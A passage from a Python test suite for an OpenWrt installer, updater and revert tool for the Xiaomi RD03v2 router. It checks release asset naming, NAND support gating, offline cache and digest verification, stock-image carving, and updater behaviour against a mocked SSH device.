        want = f"{devices.RD03V2.release_prefix}-{tail}"
        check(f"{kind}/{flav}{'/wifi' if wifi else ''} -> {tail}", got == want, got)
        # and it must be an asset that actually exists in the release
        check(f"  {tail} is published", got in rel.assets)

    try:
        rel.name_for("sysupgrade", "default", True)
        check("sysupgrade has no -wifi twin", False)
    except release.ReleaseError as e:
        check("sysupgrade has no -wifi twin", "no -wifi variant" in str(e))


def test_v2_names():
    print("\n== v2 asset naming: one image set for both selections ==")
    prefix = devices.RD03V2.release_prefix
    for tag in ("v2.0.0", "v2.0.0-rc1", "v2.1"):
        rel = release.Release({"tag_name": tag})
        check(f"{tag} is a v2 release", rel.is_v2)
        for flav in ("default", "nss"):
            check(f"{tag} {flav}: sysupgrade without -nss",
                  rel.name_for("sysupgrade", flav) == prefix + "-squashfs-sysupgrade.bin")
            check(f"{tag} {flav}: Wi-Fi RAM installer has only the wifi suffix",
                  rel.name_for("initramfs_ubi", flav, True) == prefix + "-initramfs-factory-wifi.ubi")
    for tag in ("v1.14", "v1.7", "v20.0"):
        rel = release.Release({"tag_name": tag})
        check(f"{tag} is not a v2 release", not rel.is_v2)
    check("a v1.x NSS selection keeps its -nss build",
          release.Release({"tag_name": "v1.14"}).name_for("sysupgrade", "nss")
          == prefix + "-squashfs-sysupgrade-nss.bin")
    import install
    args = install.parse_args(["nss", "--release", "v2.0.0", "--offline"])
    check("a v2 release installs from the nss selection, offline kept",
          args.flavour == "nss" and args.tag == "v2.0.0" and args.offline)
    args = install.parse_args(["standard", "--release", "v2.0.0"])
    check("a v2 release installs from the standard selection",
          args.flavour == "default" and args.tag == "v2.0.0")
    for argv in (["nss-v2"], ["--flavour", "v2"]):
        with mock.patch("sys.stderr"):
            try:
                install.parse_args(argv)
            except SystemExit as exc:
                check("no separate v2 selection: " + " ".join(argv), exc.code == 2)
            else:
                check("no separate v2 selection: " + " ".join(argv), False)


def test_v17_nand_support():
    print("\n== v1.7 nand-support.txt ==")
    d = tempfile.mkdtemp(prefix="rd03v2-nand-")
    try:
        rel = _v17_release()
        tagged = release.cache_dir(rel, d)
        os.makedirs(tagged)
        shutil.copy(NAND_SUPPORT_FIXTURE,
                    os.path.join(tagged, "nand-support.txt"))
        # download() short-circuits on a present file of the declared size, so
        # this parses the real published asset with no network.
        table = release.nand_support(rel, d)
        check("real nand-support.txt parses", isinstance(table, dict) and table,
              f"{len(table or {})} entries")
        check("only bootloader-identifiable parts are offered",
              len(table) == 12, str(len(table)))
        check("'-' rows are dropped", "-" not in table)
        check("ESMT keyed on its flash_type byte",
              "ESMT F50D1G41LB" in table.get("11", ""), table.get("11"))
        check("Winbond KW keyed on its flash_type byte",
              "W25N01KW" in table.get("be", ""), table.get("be"))

        ok, why = release.check_nand(rel, None, d, flash_type="be")
        check("v1.7 accepts a Winbond unit by flash_type", ok, why)
        ok, why = release.check_nand(rel, None, d, flash_type="0x11")
        check("0x-prefixed flash_type normalises", ok, why)
        ok, why = release.check_nand(rel, None, d, flash_type="77")
        check("an undeclared flash_type is refused", not ok, why[:70])
        ok, why = release.check_nand(rel, "ESMT F50D1G41LB", d)
        check("part-name fallback still works when no byte is known", ok, why)

        # the release, not the local version table, is the authority
        ok, why = release.check_nand(rel, "Winbond W25N01KW", d)
        check("release declaration outranks the local version table", ok, why)
        no_file = _v17_release(with_nand_file=False)
        ok, why = release.check_nand(no_file, "Winbond W25N01KW", d)
        check("without the asset it falls back to the version table",
              ok and "v1.7" in why, why[:60])
    finally:
        shutil.rmtree(d, ignore_errors=True)


def test_release_selection():
    print("\n== automatic release selection ==")
    profile = devices.RD03V2
    endpoint = f"repos/{profile.release_repo}/releases/"
    meta = {"tag_name": "v1.13", "assets": [], "draft": False,
            "prerelease": False}
    for tag in (None, "latest", "v1.13"):
        with mock.patch.object(release, "_api", return_value=meta) as api:
            rel = release.resolve(tag)
        suffix = "tags/v1.13" if tag == "v1.13" else "latest"
        check(f"release selection {tag!r} resolves to a concrete tag",
              rel.tag == "v1.13" and api.call_count == 1
              and api.call_args == mock.call(endpoint + suffix)
              and release.cache_dir(rel, "images") == "images/v1.13")

    stdout, stderr = io.StringIO(), io.StringIO()
    rate_limit = release.urllib.error.HTTPError("https://api.github.com/", 403,
                                               "rate limited", {}, None)
    gh_result = subprocess.CompletedProcess([], 0, json.dumps(meta), "")
    with mock.patch.object(release.urllib.request, "urlopen", side_effect=rate_limit), \
            mock.patch.object(release.shutil, "which", return_value="/usr/bin/gh"), \
            mock.patch.object(release.subprocess, "run", return_value=gh_result), \
            mock.patch.object(sys, "stdout", stdout), \
            mock.patch.object(sys, "stderr", stderr):
        print(release.resolve().tag)
    check("authenticated API fallback keeps a captured tag free of diagnostics",
          stdout.getvalue() == "v1.13\n" and "authenticated" in stderr.getvalue())

    for flag in ("draft", "prerelease"):
        with mock.patch.object(release, "_api", return_value={**meta, flag: True}):
            try:
                release.resolve()
                check(f"latest rejects a {flag} response", False)
            except release.ReleaseError as exc:
                check(f"latest rejects a {flag} response",
                      "published stable release" in str(exc))

    with mock.patch.object(release, "_api") as api, \
            mock.patch.object(release, "cache_dir") as cache:
        for tag in (None, "latest"):
            try:
                release.resolve(tag, offline=True)
                check(f"offline {tag!r} requires an explicit tag", False)
            except release.ReleaseError as exc:
                check(f"offline {tag!r} requires an explicit tag",
                      "explicit release tag" in str(exc))
        try:
            release.from_cache("latest")
            check("cache cannot represent an unresolved latest release", False)
        except release.ReleaseError:
            check("cache cannot represent an unresolved latest release", True)
        check("offline latest never queries GitHub or opens a cache",
              not api.called and not cache.called)

    pinned = release.Release(meta)
    with mock.patch.object(release, "_api") as api, \
            mock.patch.object(release, "from_cache", return_value=pinned) as cache:
        rel = release.resolve("v1.13", destdir="cache", offline=True)
        check("explicit offline selection uses only its tagged cache",
              rel is pinned and not api.called
              and cache.call_args == mock.call("v1.13", profile, "cache"))

    online_error = release.ReleaseError("GitHub unavailable")
    with mock.patch.object(release, "_api", side_effect=online_error), \
            mock.patch.object(release, "from_cache", return_value=pinned) as cache:
        try:
            release.resolve()
            check("latest API failure requires explicit cached selection", False)
        except release.ReleaseError as exc:
            check("latest API failure requires explicit cached selection",
                  "GitHub unavailable" in str(exc)
                  and "explicit release tag" in str(exc) and not cache.called)
        messages = []
        rel = release.resolve("v1.13", destdir="cache", log=messages.append)
        check("explicit tag retains verified cache fallback",
              rel is pinned and cache.call_args == mock.call("v1.13", profile, "cache")
              and messages == ["[!] release API unavailable; using verified v1.13 cache"])

    with mock.patch.object(release, "_api", side_effect=online_error), \
            mock.patch.object(release, "from_cache",
                              side_effect=release.ReleaseError("bad cache")):
        try:
            release.resolve("v1.13")
            check("failed fallback preserves the original API error", False)
        except release.ReleaseError as exc:
            check("failed fallback preserves the original API error", exc is online_error)


def test_release_entrypoints():
    import install
    import revert
    print("\n== release selection entrypoints and resume ==")
    profile = devices.RD03V2
    endpoint = f"repos/{profile.release_repo}/releases/"
    meta = {"tag_name": "v1.13", "assets": []}
    root = tempfile.mkdtemp(prefix="xiaomi-release-selection-")
    old_umask = os.umask(0o077)
    try:
        images = {kind: {"name": kind, "path": os.path.join(root, kind),
                         "sha256": "a" * 64}
                  for kind in profile.image_kinds}
        with mock.patch.object(chain, "local_interface", return_value=None), \
                mock.patch.object(chain, "set_log_sink", side_effect=lambda fh: fh.close()), \
                mock.patch.object(chain, "_LOG_SINK", None), \
                mock.patch.object(chain, "init_info",
                                  side_effect=AssertionError("router contacted")), \
                mock.patch.object(release, "get_images", return_value=images), \
                mock.patch.object(install, "expected_volume", return_value=(b"volume", "md5")):
            for options, suffix in (([], "latest"), (["--release", "latest"], "latest"),
                                    (["--release", "v1.13"], "tags/v1.13")):
                with mock.patch.object(release, "_api", return_value=meta) as api, \
                        mock.patch("builtins.print"):
                    rc = install.main(["--dry-run", "--outdir", root] + options)
                check(f"installer {options!r} selects the expected release",
                      rc == 0 and api.call_count == 1
                      and api.call_args == mock.call(endpoint + suffix))

            args = install.parse_args(["--transport", "wired"])
            args.images = root
            args.discover = "eth0"
            manifest = os.path.join(root, "resume.json")
            install.write_resume_manifest(
                manifest, args, profile, release.Release(meta), images, "token", None)

            def updated_api(path):
                return {**meta, "tag_name": "v1.14"} if path.endswith("/latest") else meta

            with mock.patch.object(release, "_api", side_effect=updated_api) as api, \
                    mock.patch("builtins.print"):
                rc = install.main(["--resume-manifest", manifest, "--dry-run"])
            check("resuming after a new release retains the recorded tag",
                  rc == 0 and api.call_count == 1
                  and api.call_args == mock.call(endpoint + "tags/v1.13"))

            with mock.patch.object(release, "_api") as api, \
                    mock.patch.object(release, "from_cache",
                                      return_value=release.Release(meta)) as cache, \
                    mock.patch("builtins.print"):
                rc = install.main(["--resume-manifest", manifest, "--dry-run", "--offline"])
            check("offline resume uses the recorded concrete tag without GitHub",
                  rc == 0 and not api.called
                  and cache.call_args == mock.call("v1.13", profile, root))

            args.offline = True
            install.write_resume_manifest(
                manifest, args, profile, release.Release(meta), images, "token", None)
            with mock.patch.object(release, "_api") as api, \
                    mock.patch.object(release, "from_cache",
                                      return_value=release.Release(meta)) as cache, \
                    mock.patch("builtins.print"):
                rc = install.main(["--resume-manifest", manifest, "--dry-run"])
            check("an offline install stays offline when resumed without --offline",
                  rc == 0 and not api.called
                  and cache.call_args == mock.call("v1.13", profile, root))

            with mock.patch.object(release, "_api") as api, \
                    mock.patch("builtins.print"):
                try:
                    install.main(["--dry-run", "--offline", "--outdir", root])
                    check("installer rejects offline latest before router access", False)
                except release.ReleaseError as exc:
                    check("installer rejects offline latest before router access",
                          "explicit release tag" in str(exc) and not api.called)

        for options, suffix in (([], "latest"), (["--release", "latest"], "latest"),
                                (["--release", "v1.13"], "tags/v1.13")):
            argv = ["revert.py", "--device", "rd03v2", "stock.bin",
                    "--transport", "wired", "--dry-run"] + options
            with mock.patch.object(sys, "argv", argv), \
                    mock.patch.object(release, "_api", return_value=meta) as api, \
                    mock.patch.object(revert, "verified_ram_images",
                                      side_effect=RuntimeError("stop before router")):
                try:
                    revert.main()
                except RuntimeError as exc:
                    if str(exc) != "stop before router":
                        raise
            check(f"revert {options!r} selects the expected release",
                  api.call_count == 1 and api.call_args == mock.call(endpoint + suffix))

        argv = ["revert.py", "--device", "rd03v2", "stock.bin",
                "--transport", "wired", "--offline"]
        with mock.patch.object(sys, "argv", argv), \
                mock.patch.object(release, "_api") as api, \
                mock.patch.object(revert, "verified_ram_images") as images_loader:
            try:
                revert.main()
                check("revert rejects offline latest before loading RAM images", False)
            except release.ReleaseError as exc:
                check("revert rejects offline latest before loading RAM images",
                      "explicit release tag" in str(exc)
                      and not api.called and not images_loader.called)

        for options, suffix in (([], "latest"), (["--tag", "latest"], "latest"),
                                (["--tag", "v1.13"], "tags/v1.13")):
            with mock.patch.object(release, "_api", return_value=meta) as api, \
                    mock.patch("builtins.print"):
                rc = release.main(["release.py", "--device", "rd03v2"] + options)
            check(f"release CLI {options!r} selects the expected release",
                  rc == 0 and api.call_count == 1
                  and api.call_args == mock.call(endpoint + suffix))

        with mock.patch.object(release, "_api") as api:
            try:
                release.main(["release.py", "--device", "rd03v2", "--offline"])
                check("release CLI rejects offline latest without GitHub", False)
            except release.ReleaseError as exc:
                check("release CLI rejects offline latest without GitHub",
                      "explicit release tag" in str(exc) and not api.called)
    finally:
        os.umask(old_umask)
        shutil.rmtree(root, ignore_errors=True)


def test_release_integrity():
    print("\n== release cache and integrity ==")
    one = release.Release({"tag_name": "v1.10", "assets": []})
    two = release.Release({"tag_name": "v1.11", "assets": []})
    check("release cache is tag-scoped",
          release.cache_dir(one, "images") != release.cache_dir(two, "images"))

    digest = "a" * 64
    rel = release.Release({
        "tag_name": "v1.11",
        "assets": [{"name": "image.bin", "browser_download_url": "http://x/",
                    "size": 1, "digest": f"sha256:{digest}"}],
    })
    check("matching manifest and GitHub digests are accepted",
          release.expected_digest(rel, "image.bin", digest) == digest)
    try:
        release.expected_digest(rel, "image.bin", "b" * 64)
        check("conflicting release digests fail closed", False)
    except release.ReleaseError as exc:
        check("conflicting release digests fail closed",
              "internally inconsistent" in str(exc))

    root = tempfile.mkdtemp(prefix="xiaomi-offline-release-")
    try:
        tagged = os.path.join(root, "v1.11")
        os.makedirs(tagged)
        payload = os.path.join(tagged, "image.bin")
        with open(payload, "wb") as output:
            output.write(b"verified cache")
        digest = release.sha256(payload)
        with open(os.path.join(tagged, "sha256sums.txt"), "w") as output:
            output.write(f"{digest}  image.bin\n")
        cached = release.resolve("v1.11", devices.RD03V2, root, offline=True)
        check("verified offline cache reconstructs release metadata",
              release.api_digest(cached, "image.bin") == digest)
    finally:
        shutil.rmtree(root, ignore_errors=True)

    unsigned_name = devices.RD03V2.release_prefix + "-squashfs-sysupgrade.bin"
    unsigned = release.Release({
        "tag_name": "dev",
        "assets": [{"name": unsigned_name,
                    "browser_download_url": "http://invalid/",
                    "size": 1}],
    })
    unsigned_root = tempfile.mkdtemp(prefix="unsigned-release-")
    try:
        try:
            release.get_images(unsigned, unsigned_root, kinds=("sysupgrade",))
            check("length-only release asset is refused", False)
        except release.ReleaseError as exc:
            check("length-only release asset is refused",
                  "no trusted SHA-256" in str(exc))
    finally:
        shutil.rmtree(unsigned_root, ignore_errors=True)


def test_tagged_revert_cache():
    import revert
    print("\n== tagged revert cache ==")
    root = tempfile.mkdtemp(prefix="xiaomi-revert-cache-")
    try:
        tagged = os.path.join(root, "v1.11")
        os.makedirs(tagged)
        prefix = devices.RD03V2.release_prefix
        ubi = os.path.join(tagged, prefix + "-initramfs-factory-wifi.ubi")
        itb = os.path.join(tagged, prefix + "-initramfs-uImage-wifi.itb")
        open(ubi, "wb").write(b"ubi")
        open(itb, "wb").write(b"itb")
        with open(os.path.join(tagged, "sha256sums.txt"), "w") as output:
            output.write(f"{release.sha256(ubi)}  {os.path.basename(ubi)}\n")
            output.write(f"{release.sha256(itb)}  {os.path.basename(itb)}\n")
        rel = release.from_cache("v1.11", devices.RD03V2, root)
        got_ubi, got_itb = revert.verified_ram_images(
            rel, root, wifi=True)
        check("revert uses the exact verified release image pair",
              got_ubi == ubi and got_itb == itb)
    finally:
        shutil.rmtree(root, ignore_errors=True)


def test_stock_image():
    """Carve and validate the real Xiaomi image, if it is present."""
    image = os.environ.get("XIAOMI_STOCK_IMAGE")
    if not image:
        skip("stock image carve", "set XIAOMI_STOCK_IMAGE to enable")
        return
    if not os.path.isfile(image):
        check("stock image path exists", False, image)
        return
    import restore
    print("\n== stock image carve ==")
    profile = devices.RD03V2
    payload, digest, known = restore.carve(image, profile)
    check("hash is a published one", bool(known), str(known))
    check("payload is a whole number of PEBs",
          len(payload) % profile.peb_size == 0)
    img = restore.inspect(payload, profile)
    names = {v.name for v in img.volumes.values() if v.lebs}
    check("carries kernel + ubi_rootfs", names == {"kernel", "ubi_rootfs"}, str(names))
    check("single UBI", len(img.image_seqs) == 1)
    check("fits stock slot 0", len(payload) <= profile.stock_slot0[1])

    # the erase plan must cover exactly what is above stock's slot 0
    mtd = {
        "ubi_kernel": {"index": 18,
                       "size": profile.openwrt_partitions["ubi_kernel"][1]},
        "rootfs": {"index": 19,
                   "size": profile.openwrt_partitions["rootfs"][1]},
    }
    pl = restore.plan(mtd, profile)
    _k, tail_off, tail_cnt = pl["erase_tail"]
    abs_start = profile.openwrt_partitions["ubi_kernel"][0] + tail_off
    check("tail erase starts exactly at stock slot 1",
          abs_start == profile.stock_slot0[0] + profile.stock_slot0[1],
          hex(abs_start))
    check("tail erase runs to the end of ubi_kernel",
          tail_off + tail_cnt * profile.peb_size
          == profile.openwrt_partitions["ubi_kernel"][1])
    check("rootfs erase covers the whole partition",
          pl["erase_rootfs"][2] * profile.peb_size
          == profile.openwrt_partitions["rootfs"][1])

    bad = b"XXXX" + payload[4:]
    try:
        restore.carve.__wrapped__ if False else None
        import tempfile, os as _os
        with tempfile.NamedTemporaryFile("wb", suffix=".bin", delete=False) as fh:
            fh.write(bad); bp = fh.name
        try:
            restore.carve(bp, profile); check("non-HDR1 refused", False)
        except restore.RestoreError as e:
            check("non-HDR1 refused", "HDR1" in str(e))
        finally:
            _os.unlink(bp)
    except Exception as e:
        check("non-HDR1 refused", False, str(e))


def test_expected_volume():
    d = os.environ.get("RD03V2_IMAGES")
    if not d or not os.path.isdir(d):
        return
    import glob
    import install
    print("\n== installer read-back expectation ==")
    ubi = glob.glob(os.path.join(d, "*initramfs-factory.ubi"))
    itb = glob.glob(os.path.join(d, "*initramfs-uImage.itb"))
    if not (ubi and itb):
        return
    blob, md5 = install.expected_volume(ubi[0], itb[0])
    parsed = ubiparse.UbiImage(open(ubi[0], "rb").read())
    itb_size = os.path.getsize(itb[0])
    check("expected volume derived from the real pair",
          len(blob) % parsed.leb_size() == 0
          and 0 <= len(blob) - itb_size < parsed.leb_size(),
          f"volume={len(blob)} image={itb_size} leb={parsed.leb_size()}")
    check("it is the .itb plus 0xff padding",
          blob.startswith(open(itb[0], "rb").read())
          and set(blob[os.path.getsize(itb[0]):]) == {0xFF})
    check("md5 is of the padded volume, not the .itb",
          md5 == hashlib.md5(blob).hexdigest()
          and md5 != hashlib.md5(open(itb[0], "rb").read()).hexdigest())


# ---- updater.py -------------------------------------------------------------


class _UpdateBox:
    """An installed RD03v2 as updater.py sees it over SSH.

    After the pivot the old system keeps answering for `lingers` more calls,
    which is what a real `reboot` does, before landing in `lands_in`.
    """
    MTD = ('dev:    size   erasesize  name\n'
           'mtd18: 02400000 00020000 "ubi_kernel"\n'
           'mtd19: 05180000 00020000 "rootfs"\n')

    def __init__(self, password="", rootfs="overlay", board=None, board_rc=0,
                 mtd=MTD, attached="19", lingers=0, lands_in="tmpfs",
                 memory=90000, ssid="Home", bad_copy=False, installed=None,
                 t_result="refuses", stamp_rc=0, reboots=True, bad_image=False,
                 t_force_rc=0, nand=NAND_4BIT, boot_rc=0):
        self.password, self.rootfs = password, rootfs
        self.nand = nand
        # In-place route: the release stamp, what sysupgrade -T says, and
        # whether the detached sysupgrade was started.
        self.installed, self.t_result = installed, t_result
        self.launched, self.forced_checks = False, 0
        self.stamp_rc, self.reboots, self.bad_image = stamp_rc, reboots, bad_image
        self.t_force_rc, self.boot, self.cleaned = t_force_rc, "boot-1", False
        self.boot_rc = boot_rc
        self.board = devices.RD03V2.openwrt_board if board is None else board
        self.board_rc, self.mtd, self.attached = board_rc, mtd, attached
        self.lingers, self.lands_in, self.pivoted = lingers, lands_in, False
        self.memory, self.ssid, self.bad_copy = memory, ssid, bad_copy
        self.commands, self.offered, self.backup = [], [], None

    def pivot(self):
        self.pivoted = True

    def ssh(self, host, cmd, timeout=120, check=True, passwords=None):
        offered = list(install.SSH_PASSWORDS if passwords is None else passwords)
        self.offered.append(offered)
        if self.pivoted:
            if self.lingers:
                self.lingers -= 1
            else:
                self.rootfs = self.lands_in
                if self.rootfs == "tmpfs":
                    self.password = ""
        if self.password not in offered:
            rc, out = 255, "root@box: Permission denied (publickey,password)."
        else:
            self.commands.append(cmd)
            rc, out = self.answer(cmd)
        if check and rc:
            raise install.Abort(f"ssh {cmd!r} failed: {out}")
        return rc, out

    def answer(self, cmd):
        # The carry-over before the backup: no extra files, an empty
        # sysupgrade.conf. Everything else it asks reads as empty.
        if "AUTOKEEP_DONE" in cmd:
            return 0, "AUTOKEEP_DONE"
        if "RD03V2_KEEP_EOF" in cmd:
            return 0, "RD03V2_KEEP_EOF"
        # CarryoverUndo: the copy taken before those writes, and putting it back.
        if "UNDO_READY" in cmd:
            return 0, "UNDO_READY"
        if "echo UNDONE" in cmd:
            return 0, "UNDONE"
        if "FETCH_OK" in cmd:
            return 0, "FETCH_NONE"
        if "board_name" in cmd:
            return (self.board_rc, self.board if self.board_rc == 0 else "")
        if "rootfs_type" in cmd:
            return 0, self.rootfs
        if "/proc/mtd" in cmd:
            return 0, self.mtd
        if "mtd_num" in cmd:
            return 0, self.attached
        if "MemAvailable" in cmd:
            return 0, f"MemAvailable:   {self.memory} kB"
        if "flash_type" in cmd:
            return 0, "flash_type=11\nfw_rc=0"
        if "/sys/class/mtd/mtd0/" in cmd:
            return 0, self.nand
        if "uci -q get wireless" in cmd:
            return (0, self.ssid) if self.ssid else (1, "")
        if "rd03v2-release" in cmd:
            if self.stamp_rc:
                return self.stamp_rc, "Connection reset by peer"
            return ((0, f"RD03V2_TAG='{self.installed}'\nRD03V2_BASE='x'\n")
                    if self.installed else (0, "RD03V2_NO_STAMP"))
        if "random/boot_id" in cmd:
            return ((0, self.boot) if self.boot_rc == 0
                    else (self.boot_rc, "timed out after 120s"))
        if cmd.startswith("rm -f /tmp/fw.bin"):
            self.cleaned = True
            return 0, ""
        if cmd.startswith("sysupgrade -T -F"):
            self.forced_checks += 1
            if self.t_force_rc:
                return self.t_force_rc, "Image metadata not present"
            return 0, "Image check failed but --force given - will update anyway!"
        if cmd.startswith("sysupgrade -T"):
            stamp = "Wed Nov 11 21:18:50 BRT 2026 upgrade: "
            return {
                "refuses": (1, stamp + "Boot the initramfs image and run sysupgrade "
                               "from there.\nImage check failed."),
                "accepts": (0, "verifying sysupgrade tar file integrity"),
                "objects": (1, stamp + "Boot the initramfs image and run sysupgrade "
                               "from there.\n" + stamp + "Image metadata not "
                               "present\ninvalid sysupgrade file\nImage check failed."),
            }[self.t_result]
        if "sha256sum /tmp/fw.bin" in cmd:
            return 0, ("0" * 64 if self.bad_image else "x") + "  /tmp/fw.bin"
        if "gzip -t /tmp/cfg.tar.gz" in cmd:
            return 0, "etc/config/system"
        if "busy=" in cmd:
            return 0, "probe=pgrep busy=none"
        if cmd.startswith("start-stop-daemon -S -b -x /tmp/run-sysupgrade.sh"):
            self.launched = True
            if self.reboots:
                self.boot = "boot-2"
            return 0, "rc=0 status=started"
        if cmd.startswith("touch /tmp/xiaomi-sysupgrade.ack"):
            return 0, "ack-sent"
        if "sha256sum" in cmd:
            return 0, "0" * 64 if self.bad_copy else release.sha256(self.backup)
        return 0, "up" if "echo up" in cmd else ""


def _run_update(box, argv, *, transports=None, route="eth0", routes=(), nand=(True, "ok"),
                backup=None, deadline=None, pivot_error=None, pivot_stage=None,
                tag="v2.1.1", verify_fails=False, forced_ecc="unreadable"):
    """updater.main() against `box`; returns what it did and how it ended.

    `forced_ecc` is the ECC strength the release's device trees force, None when
    they follow the chip; by default the images carry no device tree at all."""
    import contextlib
    import types
    import updater
    outcome = types.SimpleNamespace(flash=None, pivots=0, error=None, wifi=[],
                                    rootfs_at_flash=None, output="", manifest=None,
                                    uploads=[], launcher=None, verified=None,
                                    final_phase=None, final_manifest=None)
    with tempfile.TemporaryDirectory() as tmp:
        images = {}
        for kind in ("initramfs_ubi", "initramfs_itb", "sysupgrade"):
            path = os.path.join(tmp, kind)
            with open(path, "wb") as fh:
                fh.write(kind.encode())
            images[kind] = {"name": kind, "path": path, "sha256": "x", "verified": True}
        if forced_ecc != "unreadable":
            for kind, image in _ecc_images(tmp, forced_ecc).items():
                images[kind].update(image)
        def archive(path, members):
            with tarfile.open(path, "w:gz") as tf:
                for name, body in members.items():
                    info = tarfile.TarInfo(name)
                    info.size = len(body)
                    tf.addfile(info, io.BytesIO(body))
            return path
        good = archive(os.path.join(tmp, "good.tar.gz"),
                       {"etc/config/system": b"config system\n"})
        key_only = archive(os.path.join(tmp, "key-only.tar.gz"), {
            "etc/config/system": b"config system\n",
            "etc/config/dropbear": b"config dropbear\n\toption PasswordAuth 'off'\n"})

        def fake_scp_from(host, remote, local):
            if backup == "garbage":
                with open(local, "wb") as fh:
                    fh.write(b"not a tar")
            else:
                shutil.copy(good, local)
            box.backup = local

        def fake_pivot(host, ubi, itb, iface, dry_run=False, fallback=None,
                       recover_stale_lock=False):
            outcome.pivots += 1
            if pivot_error:
                # The real pivot tags how far the write got, and updater picks
                # its advice from that, so the stand-in has to tag it too.
                pivot_error.pivot_stage = pivot_stage or "write-unconfirmed"
                raise pivot_error
            box.pivot()
            return "fe80::1%eth0"

        def fake_flash(*args, **kwargs):
            outcome.flash = {"host": args[0], "cfg": args[6], "manifest": args[7],
                             "transport": args[8], "verify": args[9], "ssid": args[10],
                             "router_iface": kwargs.get("router_iface")}
            outcome.rootfs_at_flash = box.rootfs
            with open(args[7]) as fh:
                outcome.manifest = json.load(fh)

        def fake_scp_to(host, local, remote, passwords=None):
            outcome.uploads.append(remote)
            if remote == "/tmp/run-sysupgrade.sh":
                with open(local, encoding="utf-8") as fh:
                    outcome.launcher = fh.read()

        def fake_verify(profile, interface=None, fallback=None, host=None,
                        deadline_s=600, router_mac=None, expected_revision="",
                        host_iface=None):
            outcome.verified = {"host": host, "interface": interface,
                                "fallback": fallback, "revision": expected_revision,
                                "host_iface": host_iface, "router_mac": router_mac}
            if verify_fails:
                raise install.Abort("permanent OpenWrt was not verified on "
                                    f"{host or interface}: no answer")
            return host or "fe80::1%eth0"

        def fake_get_images(rel, destdir, flavour, kinds, wifi=False):
            outcome.wifi.append(wifi)
            return images

        saved_passwords = install.SSH_PASSWORDS[:], restore.SSH_PASSWORDS[:]
        umask = os.umask(0o022)
        stdout = io.StringIO()
        rel = types.SimpleNamespace(tag=tag, published="today",
                                    assets=["x-wifi.ubi"], profile=devices.RD03V2)
        transports = transports or {}
        patches = [
            mock.patch.object(install, "ssh", box.ssh),
            mock.patch.object(restore, "ssh",
                              lambda h, c, timeout=180, check=True: box.ssh(h, c, timeout, check)),
            mock.patch.object(install, "ssh_banner", return_value=("SSH-2.0-dropbear", None)),
            mock.patch.object(install, "default_routes", return_value=list(routes)),
            mock.patch.object(install.chain, "local_interface", return_value=route),
            mock.patch.object(install, "detect_transport",
                              lambda i, **k: transports.get(i, "wired")),
            mock.patch.object(install, "wait_and_discover", return_value="fe80::1%eth0"),
            mock.patch.object(release, "resolve", return_value=rel),
            mock.patch.object(release, "get_images", fake_get_images),
            mock.patch.object(release, "check_nand", return_value=nand),
            mock.patch.object(install, "expected_volume", return_value=(b"x", "md5")),
            mock.patch.object(updater.revert, "pivot_to_ram", fake_pivot),
            mock.patch.object(install, "flash", fake_flash),
            mock.patch.object(install, "scp_to", fake_scp_to),
            mock.patch.object(install, "verify_permanent_system", fake_verify),
            mock.patch.object(release, "revision", return_value="r0+new"),
            mock.patch.object(install, "neighbour_mac", return_value="aa:bb:cc:dd:ee:ff"),
            mock.patch.object(updater, "scp_from", fake_scp_from),
            mock.patch.object(updater.time, "sleep"),
        ]
        if deadline is not None:
            patches.append(mock.patch.object(updater, "RAM_DEADLINE_S", deadline))
        for patch in patches:
            patch.start()
        try:
            with contextlib.redirect_stdout(stdout):
                arguments = list(argv) + ["--outdir", os.path.join(tmp, "out"), "--yes"]
                named = {"GOOD_BACKUP": good, "KEY_ONLY_BACKUP": key_only}
                arguments = [named.get(item, item) for item in arguments]
                updater.main(arguments)
        except (install.Abort, restore.RestoreError) as exc:
            outcome.error = str(exc)
        finally:
            resume = os.path.join(tmp, "out", "resume.json")
            if os.path.exists(resume):
                with open(resume, encoding="utf-8") as fh:
                    outcome.final_manifest = json.load(fh)
                outcome.final_phase = outcome.final_manifest.get("phase")
            for patch in reversed(patches):
                patch.stop()
            chain.set_log_sink(None)
            install.SSH_PASSWORDS[:], restore.SSH_PASSWORDS[:] = saved_passwords
            os.umask(umask)
        outcome.output = stdout.getvalue()
        outcome.good_backup = good
    return outcome


def _sysupgrade_command(launcher):
    """The sysupgrade line the launcher would exec, or None."""
    for line in (launcher or "").splitlines():
        if line.startswith("exec /sbin/sysupgrade"):
            return line
    return None


def test_updater_key_auth():
    print("\n[updater: --ssh-key-auth]")
    saved = install.KEY_AUTH
    gateway = [("192.168.31.1", "eth0")]
    key = ["--interface", "eth0", "--host", "192.168.31.1", "--ssh-key-auth"]
    try:
        box = _UpdateBox(installed="v2.1.3", t_result="accepts")
        with mock.patch.object(install, "require_host_tools") as tools:
            r = _run_update(box, key + ["--config-backup", "KEY_ONLY_BACKUP"],
                            routes=gateway)
        check("key auth updates in place with the router as this host's gateway",
              r.error is None and box.launched, r.error or "")
        check("key auth asks for neither sshpass nor openssl",
              tools.call_args_list == [mock.call(password=False, key=True)],
              str(tools.call_args_list))
        check("a config that turns off password login is no warning under key auth",
              "turns off password login" not in r.output, r.output[-300:])
        check("the final check goes back to the same address, on its interface",
              (r.verified or {}).get("host") == "192.168.31.1"
              and r.verified.get("host_iface") == "eth0", str(r.verified))

        # Wi-Fi: the password rule refuses a gateway there, the key rule does not.
        wifi = {"eth0": "wifi"}
        install.KEY_AUTH = None
        r = _run_update(_UpdateBox(installed="v2.1.3", t_result="accepts"),
                        ["--interface", "eth0", "--host", "192.168.31.1"],
                        transports=wifi, routes=gateway)
        check("without key auth the router is still refused as a Wi-Fi gateway",
              "default gateway" in (r.error or ""), r.error or "")
        with mock.patch.object(install, "require_host_tools"):
            r = _run_update(_UpdateBox(installed="v2.1.3", t_result="accepts"), key,
                            transports=wifi, routes=gateway)
        check("with key auth it is accepted, as nothing secret is offered",
              r.error is None, r.error or "")

        box = _UpdateBox(installed=None)          # no v2 stamp: the RAM route
        with mock.patch.object(install, "require_host_tools") as tools:
            r = _run_update(box, key, routes=gateway)
        check("the RAM route under key auth says the installer gets the empty password",
              "has no copy of your SSH key" in r.output and r.flash is not None,
              r.error or r.output[-300:])
        check("and asks for sshpass before the pivot",
              mock.call() in tools.call_args_list, str(tools.call_args_list))
        check("the RAM installer is offered only the empty password",
              all(offer == [""] for offer in box.offered), str(box.offered))
    finally:
        install.KEY_AUTH = saved


def test_older_release_nand_gate():
    """Firmware issue #66: updater.py and revert.py, given an older tag."""
    import contextlib
    import revert
    print("\n[updater, revert: a release that cannot read this unit's NAND]")
    wired = ["--interface", "eth0"]
    eight = "ecc_strength 8\noobsize 128\nwritesize 2048\n"

    def untouched(box, r):
